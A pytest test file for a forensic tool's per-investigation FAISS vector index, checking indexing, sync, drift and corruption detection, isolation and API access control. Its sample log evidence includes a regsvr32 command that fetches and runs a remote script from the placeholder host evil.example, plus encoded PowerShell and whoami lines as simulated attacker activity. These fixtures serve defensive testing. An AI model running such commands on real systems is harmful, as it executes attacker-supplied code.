"""Phase 2.2 - persistent vector index tests.

Phase 1 records come exclusively from real uploads through the real API (parse -> normalize ->
persist -> entity/relationship extraction). The embedding model is a tiny locally built
sentence-transformers model (conftest) so the suite is offline and fast; it proves indexing,
persistence, isolation and consistency, not embedding quality. A few tests mutate or delete
*persisted* Phase 1 rows on purpose to prove drift detection - that happens only in tests.
"""
import io
import shutil
from pathlib import Path

import faiss
import numpy as np
import pytest
from sqlalchemy.exc import IntegrityError

from app.core.config import get_settings
from app.database import SessionLocal
from app.main import app
from app.models.evidence_file import EvidenceFile
from app.models.forensic_event import ForensicEvent
from app.models.relationship import Relationship
from app.models.vector_index import VectorIndex, VectorIndexEntry
from app.services.embedding_service import EmbeddingService
from app.services.vector_document_service import build_documents_for_investigation
from app.services.vector_index_service import (
    CORRUPT_INDEX_FILE,
    DIMENSION_MISMATCH,
    MISSING_INDEX,
    MISSING_INDEX_FILE,
    MISSING_SOURCE_RECORD,
    MODEL_MISMATCH,
    STALE_METADATA,
    IndexAlreadyExistsError,
    IndexConcurrentModificationError,
    IndexCorruptError,
    IndexMissingError,
    IndexModelMismatchError,
    InvestigationMismatchError,
    MissingSourceRecordError,
    VectorIndexService,
)
from tests.conftest import TINY_EMBEDDING_DIM

LOG_A = (
    b"2026-02-04T09:00:00 HOST-E event_type=login_success user=erin source_ip=10.0.0.5\n"
    b"2026-02-04T09:01:00 HOST-E event_type=process_creation user=erin process=regsvr32.exe "
    b'parent_process=explorer.exe cmd="regsvr32.exe /s /u /i:http://evil.example/a.sct scrobj.dll"\n'
)
JSON_B = (
    b'[{"timestamp": "2026-02-01T10:00:00Z", "host": "HOST-A", "user": "alice", '
    b'"event_type": "process_creation", "process_name": "powershell.exe", '
    b'"parent_process": "winword.exe", "command_line": "powershell -enc AAAA", '
    b'"destination_ip": "203.0.113.9", "sha256": "deadbeef"}]'
)
CSV_C = (
    b"timestamp,host,user,event_type,process_name,parent_process,command_line,destination_ip\n"
    b"2026-02-02T10:00:00Z,HOST-B,bob,process_creation,cmd.exe,explorer.exe,cmd.exe /c whoami,\n"
    b"2026-02-02T10:05:00Z,HOST-B,bob,network_connection,,,,203.0.113.44\n"
)


def embedder_model_id(svc):
    return svc.info.model_id


class CountingEmbedder(EmbeddingService):
    """Real EmbeddingService that records how many texts were actually embedded."""

    def __init__(self, *a, **kw):
        super().__init__(*a, **kw)
        self.texts_embedded = 0

    def embed_texts(self, texts):
        self.texts_embedded += len(list(texts))
        return super().embed_texts(texts)


@pytest.fixture(scope="module")
def embedder(tiny_model_dir):
    svc = CountingEmbedder(model_name=tiny_model_dir, device="cpu", batch_size=8)
    svc.load()
    return svc


@pytest.fixture()
def counting(embedder):
    embedder.texts_embedded = 0
    return embedder


@pytest.fixture()
def db():
    s = SessionLocal()
    try:
        yield s
    finally:
        s.close()


@pytest.fixture()
def idx():
    return VectorIndexService()


@pytest.fixture()
def new_case(client, make_user, login):
    def _new(user=None, name="Index Test"):
        user = user or make_user()
        headers = login(user.email)
        r = client.post("/api/investigations", json={"case_name": name}, headers=headers)
        assert r.status_code == 201, r.text
        return headers, r.json()["id"]

    return _new


@pytest.fixture()
def upload(client):
    def _up(headers, inv_id, name, content):
        r = client.post(
            f"/api/investigations/{inv_id}/evidence/upload",
            files={"file": (name, io.BytesIO(content), "application/octet-stream")}, headers=headers,
        )
        assert r.status_code in (200, 201), r.text

    return _up


@pytest.fixture()
def case(new_case, upload):
    """Investigation with real uploaded evidence (LOG + JSON)."""
    headers, inv_id = new_case()
    upload(headers, inv_id, "a.log", LOG_A)
    upload(headers, inv_id, "b.json", JSON_B)
    return headers, inv_id


def _index_file(idx, db, inv_id) -> Path:
    rec = db.query(VectorIndex).filter_by(investigation_id=inv_id).one()
    return idx.investigation_dir(inv_id) / rec.index_file


def _codes(issues):
    return {i.code for i in issues}


# 1. creation -------------------------------------------------------------------------- #
def test_create_index_is_genuinely_empty(db, idx, embedder, new_case):
    _, inv_id = new_case()
    res = idx.create_index(db, inv_id, embedder)
    assert res.document_count == 0
    rec = db.query(VectorIndex).filter_by(investigation_id=inv_id).one()
    assert (rec.embedding_model, rec.embedding_dimension, rec.document_count) == (embedder.info.model_id, TINY_EMBEDDING_DIM, 0)
    assert rec.index_version == 1 and rec.created_at and rec.updated_at
    path = _index_file(idx, db, inv_id)
    assert path.is_file() and faiss.read_index(str(path)).ntotal == 0
    assert idx.list_entries(db, inv_id) == []
    assert idx.verify(db, inv_id, embedder.info.model_id, embedder.dimension) == []
    with pytest.raises(IndexAlreadyExistsError):
        idx.create_index(db, inv_id, embedder)


def test_unknown_investigation_is_rejected(db, idx, embedder):
    from app.services.vector_index_service import InvestigationNotFoundError

    with pytest.raises(InvestigationNotFoundError):
        idx.create_index(db, "00000000-0000-0000-0000-000000000000", embedder)
    with pytest.raises(ValueError):  # path-traversal style ids never reach the filesystem
        idx.investigation_dir("../../etc")


# 15. empty investigation ---------------------------------------------------------------- #
def test_investigation_without_evidence_has_no_documents(db, idx, embedder, new_case):
    _, inv_id = new_case()
    res = idx.build_index(db, inv_id, embedder)
    assert res.document_count == 0 and res.added == 0 and res.embedded == 0
    assert faiss.read_index(str(_index_file(idx, db, inv_id))).ntotal == 0
    assert db.query(VectorIndexEntry).filter_by(investigation_id=inv_id).count() == 0
    assert idx.get_status(db, inv_id).healthy


# 2/3/4. real event indexing, persistence, reload ------------------------------------------- #
def test_real_events_are_indexed_and_persisted_with_metadata(db, idx, embedder, case):
    _, inv_id = case
    res = idx.build_index(db, inv_id, embedder)
    docs = build_documents_for_investigation(db, inv_id).documents
    assert res.operation == "build" and res.added == res.document_count == len(docs) > 0
    entries = idx.list_entries(db, inv_id)
    assert {e.document_id for e in entries} == {d.document_id for d in docs}
    by_doc = {d.document_id: d for d in docs}
    info = embedder.info
    for e in entries:
        d = by_doc[e.document_id]
        assert (e.investigation_id, e.source_type, e.source_id) == (inv_id, d.source_type, d.source_id)
        assert (e.event_id, e.evidence_id, e.relationship_id) == (d.event_id, d.evidence_id, d.relationship_id)
        assert (e.embedding_model, e.embedding_dimension) == (info.model_id, info.dimension)
        assert e.text_sha256 == d.text_sha256 and e.created_at and e.updated_at
    index = faiss.read_index(str(_index_file(idx, db, inv_id)))
    assert index.ntotal == len(entries)
    # The stored vector really is the embedding of the document text.
    ev_entry = next(e for e in entries if e.source_type == "forensic_event")
    stored = index.reconstruct(ev_entry.vector_id)
    expected = embedder.embed_text(by_doc[ev_entry.document_id].text)
    assert np.max(np.abs(stored - np.array(expected))) < 1e-4


def test_index_survives_restart_and_reloads(db, idx, embedder, case, tiny_model_dir):
    _, inv_id = case
    idx.build_index(db, inv_id, embedder)
    before = [(e.vector_id, e.document_id, e.source_id) for e in idx.list_entries(db, inv_id)]
    status_before = idx.get_status(db, inv_id)
    db.close()

    # "Restart": brand-new service object, brand-new DB session, brand-new embedding service.
    db2, idx2, emb2 = SessionLocal(), VectorIndexService(), EmbeddingService(model_name=tiny_model_dir, device="cpu")
    try:
        assert idx2.verify(db2, inv_id, emb2.info.model_id, emb2.dimension) == []
        after = [(e.vector_id, e.document_id, e.source_id) for e in idx2.list_entries(db2, inv_id)]
        assert after == before
        status = idx2.get_status(db2, inv_id)
        assert status.healthy and status.document_count == status_before.document_count == len(before)
        assert status.revision == status_before.revision
        assert faiss.read_index(str(_index_file(idx2, db2, inv_id))).ntotal == len(before)
        res = idx2.sync(db2, inv_id, emb2)  # reloads and finds nothing to do
        assert res.added == res.updated == res.removed == res.embedded == 0
    finally:
        db2.close()


# 5. multiple events / 14. provenance ------------------------------------------------------- #
def test_every_entry_traces_to_real_phase1_records_and_evidence(db, idx, embedder, case):
    _, inv_id = case
    idx.build_index(db, inv_id, embedder)
    entries = idx.list_entries(db, inv_id)
    types = {e.source_type for e in entries}
    assert types == {"forensic_event", "relationship"}
    n_events = db.query(ForensicEvent).filter_by(investigation_id=inv_id).count()
    assert sum(e.source_type == "forensic_event" for e in entries) == n_events >= 3
    for e in entries:
        event = db.get(ForensicEvent, e.event_id)
        evidence = db.get(EvidenceFile, e.evidence_id)
        assert event is not None and event.investigation_id == inv_id
        assert evidence is not None and evidence.investigation_id == inv_id
        assert event.evidence_file_id == evidence.id and e.evidence_sha256 == evidence.sha256
        if e.source_type == "forensic_event":
            assert e.source_id == event.id and e.relationship_id is None
        else:
            rel = db.get(Relationship, e.relationship_id)
            assert rel is not None and e.source_id == rel.id and rel.source_event_id == event.id


# 6. incremental / 7. duplicates ------------------------------------------------------------- #
def test_incremental_indexing_embeds_only_new_documents(db, idx, counting, case, upload):
    headers, inv_id = case
    idx.build_index(db, inv_id, counting)
    old = {e.document_id: e.vector_id for e in idx.list_entries(db, inv_id)}
    old_rev = db.query(VectorIndex).filter_by(investigation_id=inv_id).one().revision

    upload(headers, inv_id, "c.csv", CSV_C)
    db.expire_all()
    all_ids = {d.document_id for d in build_documents_for_investigation(db, inv_id).documents}
    expected_new = all_ids - set(old)
    assert expected_new, "new evidence must create new documents"

    counting.texts_embedded = 0
    res = idx.sync(db, inv_id, counting)
    assert res.added == len(expected_new) and res.updated == res.removed == 0
    assert res.embedded == counting.texts_embedded == len(expected_new)  # NOT the whole investigation
    assert res.unchanged == len(old) and res.revision == old_rev + 1
    now = {e.document_id: e.vector_id for e in idx.list_entries(db, inv_id)}
    assert set(now) == all_ids
    assert all(now[d] == v for d, v in old.items())  # existing vectors untouched, same ids
    assert faiss.read_index(str(_index_file(idx, db, inv_id))).ntotal == len(all_ids)

    counting.texts_embedded = 0
    res2 = idx.sync(db, inv_id, counting)  # nothing changed -> nothing embedded, nothing written
    assert (res2.added, res2.updated, res2.removed, res2.embedded) == (0, 0, 0, 0)
    assert counting.texts_embedded == 0 and res2.revision == res.revision


def test_duplicates_are_prevented(db, idx, counting, case):
    _, inv_id = case
    idx.build_index(db, inv_id, counting)
    n = len(idx.list_entries(db, inv_id))
    counting.texts_embedded = 0
    for _ in range(3):
        idx.build_index(db, inv_id, counting)
    docs = build_documents_for_investigation(db, inv_id).documents
    res = idx.index_documents(db, inv_id, docs + docs, counting)  # even a doubled list
    assert (res.added, res.updated, res.embedded) == (0, 0, 0) and res.unchanged == n
    entries = idx.list_entries(db, inv_id)
    assert len(entries) == n == len({e.document_id for e in entries}) == len({e.source_id for e in entries})
    assert faiss.read_index(str(_index_file(idx, db, inv_id))).ntotal == n
    assert counting.texts_embedded == 0


def test_database_rejects_duplicate_document_rows(db, idx, embedder, case):
    _, inv_id = case
    idx.build_index(db, inv_id, embedder)
    e = idx.list_entries(db, inv_id)[0]
    db.add(VectorIndexEntry(
        vector_index_id=e.vector_index_id, investigation_id=inv_id, vector_id=999999, document_id=e.document_id,
        source_type=e.source_type, source_id=e.source_id, event_id=e.event_id, evidence_id=e.evidence_id,
        evidence_sha256=e.evidence_sha256, text_sha256=e.text_sha256, embedding_model=e.embedding_model,
        embedding_dimension=e.embedding_dimension,
    ))
    with pytest.raises(IntegrityError):
        db.commit()
    db.rollback()


def test_changed_source_is_detected_and_only_that_document_is_reembedded(db, idx, counting, case):
    _, inv_id = case
    idx.build_index(db, inv_id, counting)
    event = db.query(ForensicEvent).filter(ForensicEvent.investigation_id == inv_id, ForensicEvent.command_line.like("%regsvr32%")).one()
    old = {e.document_id: e.vector_id for e in idx.list_entries(db, inv_id)}
    event.command_line = event.command_line + " /extra-recorded-arg"  # a persisted Phase 1 record changed
    db.commit()

    issues = idx.verify(db, inv_id, counting.info.model_id, counting.dimension)
    assert _codes(issues) == {STALE_METADATA}
    assert idx.get_status(db, inv_id).pending_update == 1
    with pytest.raises(Exception) as exc:
        idx.ensure_consistent(db, inv_id, counting)  # strict mode never continues silently
    assert type(exc.value).__name__ == "IndexStaleError"

    counting.texts_embedded = 0
    res = idx.sync(db, inv_id, counting)
    assert (res.updated, res.added, res.removed, res.embedded) == (1, 0, 0, 1) == (res.updated, 0, 0, counting.texts_embedded)
    new = {e.document_id: e.vector_id for e in idx.list_entries(db, inv_id)}
    changed = next(d for d in new if new[d] != old[d])
    assert new[changed] > old[changed] and sum(new[d] != old[d] for d in new) == 1
    assert idx.verify(db, inv_id, counting.info.model_id, counting.dimension) == []


# 8. rebuild ----------------------------------------------------------------------------------- #
def test_rebuild_recreates_index_and_keeps_ids_monotonic(db, idx, counting, case):
    _, inv_id = case
    idx.build_index(db, inv_id, counting)
    before = {e.document_id: e.vector_id for e in idx.list_entries(db, inv_id)}
    rec = db.query(VectorIndex).filter_by(investigation_id=inv_id).one()
    rev, built = rec.revision, rec.last_built_at
    counting.texts_embedded = 0
    res = idx.rebuild_index(db, inv_id, counting)
    assert res.added == res.embedded == counting.texts_embedded == len(before)  # full re-embed
    db.expire_all()
    rec = db.query(VectorIndex).filter_by(investigation_id=inv_id).one()
    assert rec.revision == rev + 1 and rec.last_built_at > built
    after = {e.document_id: e.vector_id for e in idx.list_entries(db, inv_id)}
    assert set(after) == set(before) and min(after.values()) > max(before.values())
    assert idx.verify(db, inv_id, counting.info.model_id, counting.dimension) == []
    files = sorted(p.name for p in idx.investigation_dir(inv_id).iterdir())
    assert files == [rec.index_file]  # superseded files are cleaned up


# 9. missing index -------------------------------------------------------------------------------- #
def test_missing_index_is_reported_not_papered_over(db, idx, embedder, case):
    _, inv_id = case
    assert _codes(idx.verify(db, inv_id)) == {MISSING_INDEX}
    status = idx.get_status(db, inv_id)
    assert not status.exists and not status.healthy and status.document_count == 0
    with pytest.raises(IndexMissingError):
        idx.sync(db, inv_id, embedder)
    with pytest.raises(IndexMissingError):
        idx.ensure_consistent(db, inv_id, embedder)
    assert idx.list_entries(db, inv_id) == []  # nothing was created implicitly


def test_missing_index_file_is_detected(db, idx, embedder, case):
    _, inv_id = case
    idx.build_index(db, inv_id, embedder)
    _index_file(idx, db, inv_id).unlink()
    assert MISSING_INDEX_FILE in _codes(idx.verify(db, inv_id))
    with pytest.raises(IndexMissingError):
        idx.sync(db, inv_id, embedder)
    assert not idx.get_status(db, inv_id).healthy
    idx.rebuild_index(db, inv_id, embedder)  # the documented repair
    assert idx.verify(db, inv_id, embedder.info.model_id, embedder.dimension) == []


# 10. corrupt index -------------------------------------------------------------------------------- #
@pytest.mark.parametrize("damage", ["truncate", "garbage", "garbage_with_matching_sha", "swap_in_other_valid_index"])
def test_corrupt_index_is_rejected_and_repairable(db, idx, embedder, case, new_case, upload, damage):
    headers, inv_id = case
    idx.build_index(db, inv_id, embedder)
    path = _index_file(idx, db, inv_id)
    if damage == "truncate":
        path.write_bytes(path.read_bytes()[:40])
    elif damage == "garbage":
        path.write_bytes(b"not a faiss index at all")
    elif damage == "garbage_with_matching_sha":  # passes the hash check, must still fail the FAISS read
        import hashlib

        path.write_bytes(b"not a faiss index at all")
        db.query(VectorIndex).filter_by(investigation_id=inv_id).update({"index_sha256": hashlib.sha256(path.read_bytes()).hexdigest()})
        db.commit()
    else:  # a perfectly valid index belonging to a different investigation
        h2, other = new_case()
        upload(h2, other, "c.csv", CSV_C)
        idx.build_index(db, other, embedder)
        shutil.copyfile(_index_file(idx, db, other), path)

    assert CORRUPT_INDEX_FILE in _codes(idx.verify(db, inv_id))
    revision = db.query(VectorIndex).filter_by(investigation_id=inv_id).one().revision
    for op in (idx.sync, idx.ensure_consistent):
        with pytest.raises(IndexCorruptError):
            op(db, inv_id, embedder)
    db.expire_all()
    assert db.query(VectorIndex).filter_by(investigation_id=inv_id).one().revision == revision  # nothing written on top
    assert not idx.get_status(db, inv_id).healthy
    idx.rebuild_index(db, inv_id, embedder)
    assert idx.verify(db, inv_id, embedder.info.model_id, embedder.dimension) == []


def test_metadata_disagreeing_with_faiss_is_detected(db, idx, embedder, case):
    _, inv_id = case
    idx.build_index(db, inv_id, embedder)
    victim = idx.list_entries(db, inv_id)[0]
    db.delete(victim)  # persisted mapping lost a row but the vector is still in FAISS
    db.commit()
    codes = _codes(idx.verify(db, inv_id))
    assert {"count_mismatch", "id_mismatch"} <= codes
    with pytest.raises(IndexCorruptError):
        idx.sync(db, inv_id, embedder)


# 11. model / dimension mismatch ---------------------------------------------------------------------- #
def test_model_mismatch_is_detected_and_rebuild_adopts_new_model(db, idx, embedder, case, tiny_model_dir_copy):
    _, inv_id = case
    idx.build_index(db, inv_id, embedder)
    other = EmbeddingService(model_name=tiny_model_dir_copy, device="cpu")  # same dimension, different identity
    assert MODEL_MISMATCH in _codes(idx.verify(db, inv_id, other.info.model_id, other.dimension))
    with pytest.raises(IndexModelMismatchError):
        idx.sync(db, inv_id, other)
    status = idx.get_status(db, inv_id, expected_model=other.info.model_id)  # status never loads a model
    assert not status.healthy and MODEL_MISMATCH in _codes(status.issues)
    idx.rebuild_index(db, inv_id, other)
    assert {e.embedding_model for e in idx.list_entries(db, inv_id)} == {other.info.model_id}
    assert idx.verify(db, inv_id, other.info.model_id, other.dimension) == []


def test_dimension_mismatch_is_detected(db, idx, embedder, case, tiny_model_dir_other_dim):
    _, inv_id = case
    idx.build_index(db, inv_id, embedder)
    small = EmbeddingService(model_name=tiny_model_dir_other_dim, device="cpu")
    assert small.dimension == 16 != embedder.dimension
    assert DIMENSION_MISMATCH in _codes(idx.verify(db, inv_id, small.info.model_id, small.dimension))
    with pytest.raises(Exception) as exc:
        idx.sync(db, inv_id, small)
    assert any(i.code == DIMENSION_MISMATCH for i in exc.value.issues)
    idx.rebuild_index(db, inv_id, small)
    assert db.query(VectorIndex).filter_by(investigation_id=inv_id).one().embedding_dimension == 16


# 14b. missing source records ----------------------------------------------------------------------------- #
def test_deleted_source_records_are_detected_and_removed_on_sync(db, idx, embedder, case):
    _, inv_id = case
    idx.build_index(db, inv_id, embedder)
    total = len(idx.list_entries(db, inv_id))
    evidence = db.query(EvidenceFile).filter_by(investigation_id=inv_id, original_filename="b.json").one()
    gone_events = {e.id for e in db.query(ForensicEvent).filter_by(evidence_file_id=evidence.id)}
    db.delete(evidence)  # cascades to its events (Phase 1 behaviour)
    db.commit()

    issues = idx.verify(db, inv_id, embedder.info.model_id, embedder.dimension)
    assert _codes(issues) == {MISSING_SOURCE_RECORD}
    with pytest.raises(MissingSourceRecordError):
        idx.ensure_consistent(db, inv_id, embedder)
    assert idx.get_status(db, inv_id).pending_remove >= len(gone_events)

    res = idx.sync(db, inv_id, embedder)  # repairable drift: removed, and reported (not silent)
    assert res.removed >= len(gone_events) and res.added == 0
    left = idx.list_entries(db, inv_id)
    assert len(left) == total - res.removed and not ({e.event_id for e in left} & gone_events)
    assert idx.verify(db, inv_id, embedder.info.model_id, embedder.dimension) == []
    assert faiss.read_index(str(_index_file(idx, db, inv_id))).ntotal == len(left)


def test_index_documents_rejects_documents_without_real_sources(db, idx, embedder, case):
    _, inv_id = case
    idx.build_index(db, inv_id, embedder)
    doc = build_documents_for_investigation(db, inv_id).documents[0]
    db.query(ForensicEvent).filter_by(id=doc.event_id).delete()
    db.commit()
    with pytest.raises(MissingSourceRecordError):
        idx.index_documents(db, inv_id, [doc], embedder)


def test_remove_documents(db, idx, embedder, case):
    _, inv_id = case
    idx.build_index(db, inv_id, embedder)
    entries = idx.list_entries(db, inv_id)
    victim = entries[0]
    res = idx.remove_documents(db, inv_id, [victim.document_id, "unknown-id"], embedder)
    assert res.removed == 1
    left = {e.document_id for e in idx.list_entries(db, inv_id)}
    assert victim.document_id not in left and len(left) == len(entries) - 1
    assert victim.vector_id not in {int(x) for x in faiss.vector_to_array(
        faiss.read_index(str(_index_file(idx, db, inv_id))).id_map)}
    # The source record still exists, so the removal is simply "not yet indexed" - pending, not an inconsistency.
    assert idx.verify(db, inv_id, embedder.info.model_id, embedder.dimension) == []
    assert idx.get_status(db, inv_id).pending_add == 1
    res = idx.sync(db, inv_id, embedder)  # the source still exists -> sync re-adds it (index follows Phase 1)
    assert res.added == 1


# 12. investigation isolation ---------------------------------------------------------------------------- #
def test_investigation_isolation(db, idx, embedder, new_case, upload):
    # Same bytes in both investigations: the strongest case for accidental cross-contamination.
    ha, inv_a = new_case(name="A")
    hb, inv_b = new_case(name="B")
    for h, i in ((ha, inv_a), (hb, inv_b)):
        upload(h, i, "a.log", LOG_A)
    upload(hb, inv_b, "c.csv", CSV_C)  # B additionally has data A lacks
    idx.build_index(db, inv_a, embedder)
    idx.build_index(db, inv_b, embedder)

    ea, eb = idx.list_entries(db, inv_a), idx.list_entries(db, inv_b)
    assert ea and eb and {e.investigation_id for e in ea} == {inv_a} and {e.investigation_id for e in eb} == {inv_b}
    assert not {e.document_id for e in ea} & {e.document_id for e in eb}
    assert not {e.source_id for e in ea} & {e.source_id for e in eb}
    assert not {e.evidence_id for e in ea} & {e.evidence_id for e in eb}

    path_a, path_b = _index_file(idx, db, inv_a), _index_file(idx, db, inv_b)
    assert path_a.parent != path_b.parent
    index_a = faiss.read_index(str(path_a))
    ids_a = {int(x) for x in faiss.vector_to_array(index_a.id_map)}
    assert ids_a == {e.vector_id for e in ea}
    assert index_a.ntotal == len(ea) < faiss.read_index(str(path_b)).ntotal

    # Test-level nearest-neighbour search (retrieval itself is Session 2.3): even a query built from
    # B's exclusive content can only ever return vectors that belong to A.
    b_only = next(e for e in eb if e.source_type == "forensic_event" and e.document_id not in {x.document_id for x in ea})
    b_doc = next(d for d in build_documents_for_investigation(db, inv_b).documents if d.document_id == b_only.document_id)
    q = np.array([embedder.embed_text(b_doc.text)], dtype="float32")
    _, hits = index_a.search(q, index_a.ntotal)
    owners = {e.vector_id: e.investigation_id for e in ea}
    assert {int(h) for h in hits[0] if h != -1} <= set(owners) and {owners[int(h)] for h in hits[0]} == {inv_a}

    # Documents from B cannot be pushed into A's index.
    b_docs = build_documents_for_investigation(db, inv_b).documents
    with pytest.raises(InvestigationMismatchError):
        idx.index_documents(db, inv_a, b_docs, embedder)
    assert len(idx.list_entries(db, inv_a)) == len(ea)

    # Changes to A never touch B (and vice versa).
    b_rev = db.query(VectorIndex).filter_by(investigation_id=inv_b).one().revision
    idx.remove_documents(db, inv_a, [ea[0].document_id], embedder)
    idx.rebuild_index(db, inv_a, embedder)
    db.expire_all()
    assert db.query(VectorIndex).filter_by(investigation_id=inv_b).one().revision == b_rev
    assert [e.document_id for e in idx.list_entries(db, inv_b)] == [e.document_id for e in eb]
    assert idx.verify(db, inv_b, embedder.info.model_id, embedder.dimension) == []

    # Swapping B's index file into A's slot is caught, not served.
    shutil.copyfile(path_b, _index_file(idx, db, inv_a))
    assert CORRUPT_INDEX_FILE in _codes(idx.verify(db, inv_a))

    # Deleting A's index leaves B's intact.
    assert idx.delete_index(db, inv_a) is True
    assert not idx.investigation_dir(inv_a).exists() and idx.list_entries(db, inv_a) == []
    assert idx.verify(db, inv_b, embedder.info.model_id, embedder.dimension) == []


# 13. unauthorized indexing / API ------------------------------------------------------------------------- #
@pytest.fixture()
def api_embedder(embedder):
    from app.api.vector_index import get_embedder

    app.dependency_overrides[get_embedder] = lambda: embedder
    yield embedder
    app.dependency_overrides.pop(get_embedder, None)


def test_unauthorized_users_cannot_index_or_inspect(client, make_user, login, db, idx, case, api_embedder):
    _, inv_id = case
    intruder = login(make_user().email)
    base = f"/api/investigations/{inv_id}/vector-index"
    for method, path in (("get", ""), ("post", "/build"), ("post", "/rebuild")):
        assert getattr(client, method)(base + path).status_code == 401  # anonymous
        r = getattr(client, method)(base + path, headers=intruder)
        assert r.status_code == 404, (method, path, r.text)  # existence not revealed
    assert db.query(VectorIndex).filter_by(investigation_id=inv_id).count() == 0
    assert not idx.investigation_dir(inv_id).exists()  # nothing was built or written


def test_owner_can_build_incrementally_and_inspect_via_api(client, db, idx, case, upload, api_embedder, monkeypatch):
    headers, inv_id = case
    base = f"/api/investigations/{inv_id}/vector-index"
    st = client.get(base, headers=headers).json()
    assert st["exists"] is False and st["healthy"] is False and st["issues"][0]["code"] == MISSING_INDEX

    built = client.post(base + "/build", headers=headers)
    assert built.status_code == 200, built.text
    body = built.json()
    n_docs = len(build_documents_for_investigation(db, inv_id).documents)
    assert body["operation"] == "build" and body["added"] == body["document_count"] == n_docs

    st = client.get(base, headers=headers).json()
    assert st["exists"] and st["document_count"] == n_docs and st["embedding_dimension"] == TINY_EMBEDDING_DIM
    assert st["counts_by_source_type"]["forensic_event"] >= 3
    # The configured default model (BAAI/...) differs from the tiny test model the index was built with:
    # status flags it, and reports the pending diff as unknown (None) rather than a misleading 0.
    assert any(i["code"] == MODEL_MISMATCH for i in st["issues"]) and st["healthy"] is False
    assert st["pending_add"] is None and st["pending_update"] is None and st["pending_remove"] is None
    monkeypatch.setattr(get_settings(), "embedding_model_name", embedder_model_id(api_embedder))
    st = client.get(base, headers=headers).json()
    assert st["healthy"] is True and st["issues"] == [] and st["pending_add"] == 0

    upload(headers, inv_id, "c.csv", CSV_C)
    assert client.get(base, headers=headers).json()["pending_add"] > 0
    again = client.post(base + "/build", headers=headers).json()
    assert again["operation"] == "sync" and again["added"] > 0 and again["updated"] == 0 and again["embedded"] == again["added"]
    assert client.post(base + "/rebuild", headers=headers).json()["added"] == again["document_count"]


def test_api_reports_inconsistent_index_as_409_with_issues(client, db, idx, case, api_embedder):
    headers, inv_id = case
    base = f"/api/investigations/{inv_id}/vector-index"
    client.post(base + "/build", headers=headers)
    _index_file(idx, db, inv_id).write_bytes(b"garbage")
    r = client.post(base + "/build", headers=headers)
    assert r.status_code == 409
    assert any(i["code"] == CORRUPT_INDEX_FILE for i in r.json()["detail"]["issues"])
    assert client.post(base + "/rebuild", headers=headers).status_code == 200  # documented repair


# crash safety / concurrency ---------------------------------------------------------------------------------- #
def test_failed_commit_leaves_previous_index_intact(db, idx, embedder, case, upload, monkeypatch):
    headers, inv_id = case
    idx.build_index(db, inv_id, embedder)
    good = _index_file(idx, db, inv_id)
    revision = db.query(VectorIndex).filter_by(investigation_id=inv_id).one().revision
    upload(headers, inv_id, "c.csv", CSV_C)
    db.expire_all()

    real_commit = db.commit

    def boom():
        raise RuntimeError("simulated crash before commit")

    monkeypatch.setattr(db, "commit", boom)
    with pytest.raises(RuntimeError):
        idx.sync(db, inv_id, embedder)
    monkeypatch.setattr(db, "commit", real_commit)

    db.expire_all()
    assert good.is_file() and db.query(VectorIndex).filter_by(investigation_id=inv_id).one().revision == revision
    assert [p.name for p in idx.investigation_dir(inv_id).iterdir()] == [good.name]  # half-written file removed
    assert _codes(idx.verify(db, inv_id, embedder.info.model_id, embedder.dimension)) == set()  # old state still valid
    assert idx.sync(db, inv_id, embedder).added > 0  # and a retry succeeds


def test_embedding_failure_changes_nothing(db, idx, embedder, case, upload, monkeypatch):
    headers, inv_id = case
    idx.build_index(db, inv_id, embedder)
    revision = db.query(VectorIndex).filter_by(investigation_id=inv_id).one().revision
    upload(headers, inv_id, "c.csv", CSV_C)
    monkeypatch.setattr(EmbeddingService, "embed_texts", lambda self, t: (_ for _ in ()).throw(RuntimeError("model died")))
    with pytest.raises(RuntimeError):
        idx.sync(db, inv_id, embedder)
    monkeypatch.undo()
    db.expire_all()
    assert db.query(VectorIndex).filter_by(investigation_id=inv_id).one().revision == revision
    # Old index untouched and still valid; the new events are simply still pending.
    assert idx.verify(db, inv_id, embedder.info.model_id, embedder.dimension) == []
    assert idx.get_status(db, inv_id).pending_add > 0
    assert len(list(idx.investigation_dir(inv_id).iterdir())) == 1
    assert idx.sync(db, inv_id, embedder).added > 0


def test_stale_writer_is_rejected_and_cannot_destroy_live_index(db, idx, embedder, case, upload):
    headers, inv_id = case
    idx.build_index(db, inv_id, embedder)
    db_b = SessionLocal()
    try:
        record_a = idx._get_record(db, inv_id)  # writer A loads the index...
        _, _, index_a = idx._verify_structure(db, inv_id, record_a, None, None)
        upload(headers, inv_id, "c.csv", CSV_C)
        idx.sync(db_b, inv_id, embedder)  # ...writer B commits first
        live = _index_file(idx, db_b, inv_id)
        with pytest.raises(IndexConcurrentModificationError):
            idx._apply(db, inv_id, record_a, index_a, {}, [], [], model_id=embedder.info.model_id,
                       dimension=embedder.dimension, operation="stale")
        assert live.is_file()
        assert idx.verify(db_b, inv_id, embedder.info.model_id, embedder.dimension) == []
    finally:
        db_b.close()
